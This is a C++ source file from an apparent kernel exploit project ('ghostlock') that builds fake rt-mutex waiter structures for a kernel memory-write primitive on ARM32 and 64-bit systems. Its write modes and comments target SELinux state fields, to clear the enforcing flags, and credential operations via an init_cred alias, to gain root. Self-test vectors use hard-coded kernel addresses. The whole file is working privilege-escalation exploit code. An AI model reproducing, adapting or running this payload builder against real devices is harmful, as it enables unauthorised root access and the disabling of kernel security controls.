#include "memory/payload_builder.h"

#include "kernel/target.h"

#include <cstring>

#include <algorithm>
#include <array>
#include <cstddef>
#include <iterator>
#include <limits>
#include <span>

using namespace ghostlock;

namespace {
#if !defined(GHOSTLOCK_ARM32)
    void store64(unsigned char *p, size_t off, uint64_t value) {
        memcpy(p + off, &value, sizeof(value));
    }


    uint64_t load64(const unsigned char *p, size_t off) {
        uint64_t value;
        memcpy(&value, p + off, sizeof(value));
        return value;
    }

    bool span_store64(std::span<std::byte> bytes, size_t offset,
                      uint64_t value) noexcept {
        if (offset > bytes.size() || sizeof(value) > bytes.size() - offset) {
            return false;
        }
        memcpy(bytes.data() + offset, &value, sizeof(value));
        return true;
    }
#else
    uint32_t load32(const unsigned char *p, size_t off) {
        uint32_t value;
        memcpy(&value, p + off, sizeof(value));
        return value;
    }
#endif

    bool span_store_pointer(std::span<std::byte> bytes, size_t offset,
                            uintptr_t value) noexcept {
#if defined(GHOSTLOCK_ARM32)
        const uint32_t narrowed = static_cast<uint32_t>(value);
        if (offset > bytes.size() || sizeof(narrowed) > bytes.size() - offset ||
            static_cast<uintptr_t>(narrowed) != value) {
            return false;
        }
        memcpy(bytes.data() + offset, &narrowed, sizeof(narrowed));
        return true;
#else
        return span_store64(bytes, offset, value);
#endif
    }
} // namespace

namespace ghostlock::memory {
    bool encode_compact_waiter(std::span<std::byte> waiter,
                               const WriteRequest &request,
                               const PayloadWriteLayout &layout) noexcept {
        if (waiter.size() < kCompactWaiterBytes) return false;
#if defined(GHOSTLOCK_ARM32)
        if (layout.right) {
            return span_store_pointer(waiter, 0x0c, layout.right) &&
                   span_store_pointer(waiter, 0x10, 0) &&
                   span_store_pointer(waiter, 0x14, request.target);
        }
        return span_store_pointer(waiter, 0x0c, layout.parent) &&
               span_store_pointer(waiter, 0x10, layout.right) &&
               span_store_pointer(waiter, 0x14, layout.left);
#else
        if (layout.right) {
            return span_store64(waiter, 0x18, layout.right) &&
                   span_store64(waiter, 0x20, 0) &&
                   span_store64(waiter, 0x28, request.target);
        }
        return span_store64(waiter, 0x18, layout.parent) &&
               span_store64(waiter, 0x20, layout.right) &&
               span_store64(waiter, 0x28, layout.left);
#endif
    }

    bool encode_multicast_waiter(std::span<std::byte> buffer,
                                 size_t waiter_offset, size_t task_offset, size_t lock_offset,
                                 uintptr_t fake_task, uintptr_t fake_lock) noexcept {
        return span_store_pointer(buffer, waiter_offset + task_offset, fake_task) &&
               span_store_pointer(buffer, waiter_offset + lock_offset, fake_lock);
    }

    PayloadWriteLayout payload_write_layout(
        const WriteRequest *request, uintptr_t page_base,
        uintptr_t default_fops, uintptr_t credential_fops,
        uintptr_t init_cred_alias) {
        PayloadWriteLayout layout = {
            .fops = default_fops,
        };
        if (!request || request->mode == WriteMode::Disabled) return layout;

        if (request->preserve_child) {
            layout.right = request->mode == WriteMode::Credential
                               ? init_cred_alias
#if defined(GHOSTLOCK_ARM32)
                               /* state base: page bytes clear disabled/enforcing;
                                * byte 3 must preserve initialized. */
                               : page_base;
#else
                               : page_base + 0x100;
#endif
        }
        if (request->mode == WriteMode::Credential) {
            layout.fops = credential_fops;
#if !defined(GHOSTLOCK_ARM32)
            layout.needs_credential_copy = true;
#endif
        }
        layout.parent = request->target - kernel::RB_PARENT_WRITE_DELTA;
        return layout;
    }

    void build_compact_waiter_payload(
        unsigned char *waiter, const WriteRequest *request,
        const PayloadWriteLayout *layout) {
        if (!waiter || !request || !layout) return;
        (void) encode_compact_waiter(
            {
                reinterpret_cast<std::byte *>(waiter),
                kCompactWaiterBytes
            },
            *request, *layout);
    }

    int32_t payload_write_layout_matches_request(
        const WriteRequest *request, const PayloadWriteLayout *layout) {
        if (!request || !layout || request->mode == WriteMode::Disabled) return 0;
        return request->preserve_child ? layout->right != 0 : layout->right == 0;
    }

    int32_t payload_write_layout_accepts_page(
        const WriteRequest *request, const PayloadWriteLayout *layout) {
        if (!payload_write_layout_matches_request(request, layout)) return 0;
        /* W1 stores its page-derived value across selinux_state fields. */
        if (request->mode == WriteMode::Zero && request->preserve_child) {
#if defined(GHOSTLOCK_ARM32)
            /* The stored value is a pointer to our own page. A.291 has
             * disabled/enforcing in bytes 0/1 and initialized in byte 3, so
             * 4-KiB alignment is insufficient: require a 64-KiB-aligned value
             * to clear both bools, and an odd high byte to keep initialized. */
            if ((layout->right & 0xffffU) != 0) return 0;
            if (((layout->right >> 24) & 1) == 0) return 0;
#else
            /* Target is enforcing; initialized is byte 2 of the stored value. */
            if (((layout->right >> 16) & 1) == 0) return 0;
#endif
        }
        return 1;
    }

    void build_multicast_waiter_payload(
        unsigned char *buffer, size_t waiter_offset, size_t task_offset,
        size_t lock_offset, uintptr_t fake_task, uintptr_t fake_lock) {
        if (!buffer) return;
        const size_t required = waiter_offset +
                                std::max(task_offset, lock_offset) + kernel::KERNEL_POINTER_BYTES;
        (void) encode_multicast_waiter(
            {reinterpret_cast<std::byte *>(buffer), required}, waiter_offset,
            task_offset, lock_offset, fake_task, fake_lock);
    }

    int32_t payload_builder_fixed_vector_test(void) {
#if defined(GHOSTLOCK_ARM32)
        static const struct {
            uintptr_t target;
            WriteMode mode;
            int32_t leaf;
            uintptr_t expected_pc;
            uintptr_t expected_left;
        } vectors[] = {
            {0xc1023000U, WriteMode::Zero, 1, 0xc1022ffcU, 0},
            {0xc1024000U, WriteMode::Zero, 0, 0xc7830000U, 0xc1024000U},
            {0xc1025000U, WriteMode::Credential, 0, 0xc1b17e20U, 0xc1025000U},
        };
        const uintptr_t page = 0xc7830000U;
        const uintptr_t init_cred = 0xc1b17e20U;
        for (size_t i = 0; i < std::size(vectors); ++i) {
            std::array<unsigned char, kCompactWaiterBytes> current{};
            const WriteRequest request = WriteRequest::make(
                vectors[i].target, vectors[i].mode, vectors[i].leaf != 0);
            PayloadWriteLayout layout = payload_write_layout(
                &request, page, 0x1111, 0x2222, init_cred);
            build_compact_waiter_payload(current.data(), &request, &layout);
            if (load32(current.data(), 0x0c) != vectors[i].expected_pc ||
                load32(current.data(), 0x10) != 0 ||
                load32(current.data(), 0x14) != vectors[i].expected_left ||
                !payload_write_layout_matches_request(&request, &layout) ||
                !payload_write_layout_accepts_page(&request, &layout))
                return 0;
        }
        const WriteRequest w1 = WriteRequest::make(0xc1024000U, WriteMode::Zero, false);
        PayloadWriteLayout rejected = payload_write_layout(
            &w1, 0xc8820000U, 0x1111, 0x2222, init_cred);
        if (payload_write_layout_accepts_page(&w1, &rejected)) return 0;
        PayloadWriteLayout only_4k_aligned = payload_write_layout(
            &w1, 0xc7831000U, 0x1111, 0x2222, init_cred);
        if (payload_write_layout_accepts_page(&w1, &only_4k_aligned)) return 0;
        rejected.right = 0;
        if (payload_write_layout_matches_request(&w1, &rejected)) return 0;

        std::array<unsigned char, 0x104> legacy_stamp{};
        std::array<unsigned char, 0x104> current_stamp{};
        const uint32_t fake_task = 0xc8831280U;
        const uint32_t fake_lock = 0xc882fe80U;
        legacy_stamp[0x8c + 0x18] = 0x80;
        legacy_stamp[0x8c + 0x19] = 0x12;
        legacy_stamp[0x8c + 0x1a] = 0x83;
        legacy_stamp[0x8c + 0x1b] = 0xc8;
        legacy_stamp[0x8c + 0x1c] = 0x80;
        legacy_stamp[0x8c + 0x1d] = 0xfe;
        legacy_stamp[0x8c + 0x1e] = 0x82;
        legacy_stamp[0x8c + 0x1f] = 0xc8;
        build_multicast_waiter_payload(
            current_stamp.data(), 0x8c, 0x18, 0x1c, fake_task, fake_lock);
        if (memcmp(legacy_stamp.data(), current_stamp.data(), legacy_stamp.size()) != 0)
            return 0;
        std::byte undersized[0x17]{};
        if (encode_compact_waiter(undersized, w1, rejected)) return 0;
        std::array<std::byte, 0x90> multicast_small{};
        if (encode_multicast_waiter(
            multicast_small, 0x8c, 0x18, 0x1c, fake_task, fake_lock))
            return 0;
        std::array<std::byte, 0x104> bounded_stamp{};
        if constexpr (sizeof(uintptr_t) > sizeof(uint32_t)) {
            if (encode_multicast_waiter(
                bounded_stamp, 0x8c, 0x18, 0x1c,
                std::numeric_limits<uintptr_t>::max(), fake_lock))
                return 0;
        }
        return 1;
#else
        static const struct {
            uintptr_t target;
            WriteMode mode;
            int32_t leaf;
            uintptr_t expected_pc;
            uintptr_t expected_left;
        } vectors[] = {
            {
                0xffffff8000123000ULL, WriteMode::Zero, 1,
                0xffffff8000122ff8ULL, 0
            },
            {
                0xffffff8000124000ULL, WriteMode::Zero, 0,
                0xffffff8800210100ULL, 0xffffff8000124000ULL
            },
            {
                0xffffff8000125000ULL, WriteMode::Credential, 0,
                0xffffff802abfd588ULL, 0xffffff8000125000ULL
            },
        };
        const uintptr_t page = 0xffffff8800210000ULL;
        const uintptr_t init_cred = 0xffffff802abfd588ULL;
        for (size_t i = 0; i < std::size(vectors); ++i) {
            std::array<unsigned char, kCompactWaiterBytes> current{};
            const WriteRequest request = WriteRequest::make(
                vectors[i].target, vectors[i].mode, vectors[i].leaf != 0);
            PayloadWriteLayout layout = payload_write_layout(
                &request, page, 0x1111, 0x2222, init_cred);
            build_compact_waiter_payload(current.data(), &request, &layout);
            if (load64(current.data(), 0x18) != vectors[i].expected_pc ||
                load64(current.data(), 0x20) != 0 ||
                load64(current.data(), 0x28) != vectors[i].expected_left ||
                !payload_write_layout_matches_request(&request, &layout) ||
                !payload_write_layout_accepts_page(&request, &layout))
                return 0;
        }
        const WriteRequest w1 = WriteRequest::make(
            0xffffff8000124000ULL, WriteMode::Zero, false);
        PayloadWriteLayout rejected = payload_write_layout(
            &w1, 0xffffff8800200000ULL, 0x1111, 0x2222, init_cred);
        if (payload_write_layout_accepts_page(&w1, &rejected)) return 0;
        rejected.right = 0;
        if (payload_write_layout_matches_request(&w1, &rejected)) return 0;

        std::array < unsigned char, 0x80 > legacy_stamp{};
        std::array < unsigned char, 0x80 > current_stamp{};
        store64(legacy_stamp.data(), 0x20 + 0x28, 0xffffff8800005800ULL);
        store64(legacy_stamp.data(), 0x20 + 0x30, 0xffffff8800001000ULL);
        build_multicast_waiter_payload(
            current_stamp.data(), 0x20, 0x28, 0x30,
            0xffffff8800005800ULL, 0xffffff8800001000ULL);
        if (memcmp(legacy_stamp.data(), current_stamp.data(),
                   legacy_stamp.size()) != 0)
            return 0;
        std::byte undersized[0x2f]{};
        if (encode_compact_waiter(undersized, w1, rejected)) return 0;
        /* Multicast geometry that would run past the supplied span is rejected
     * instead of written out of bounds. */
        std::array<std::byte, 0x40> multicast_small{};
        if (encode_multicast_waiter(
            multicast_small, 0x20, 0x28, 0x30, 0x1111, 0x2222))
            return 0;
        return 1;
#endif
    }
} // namespace ghostlock::memory
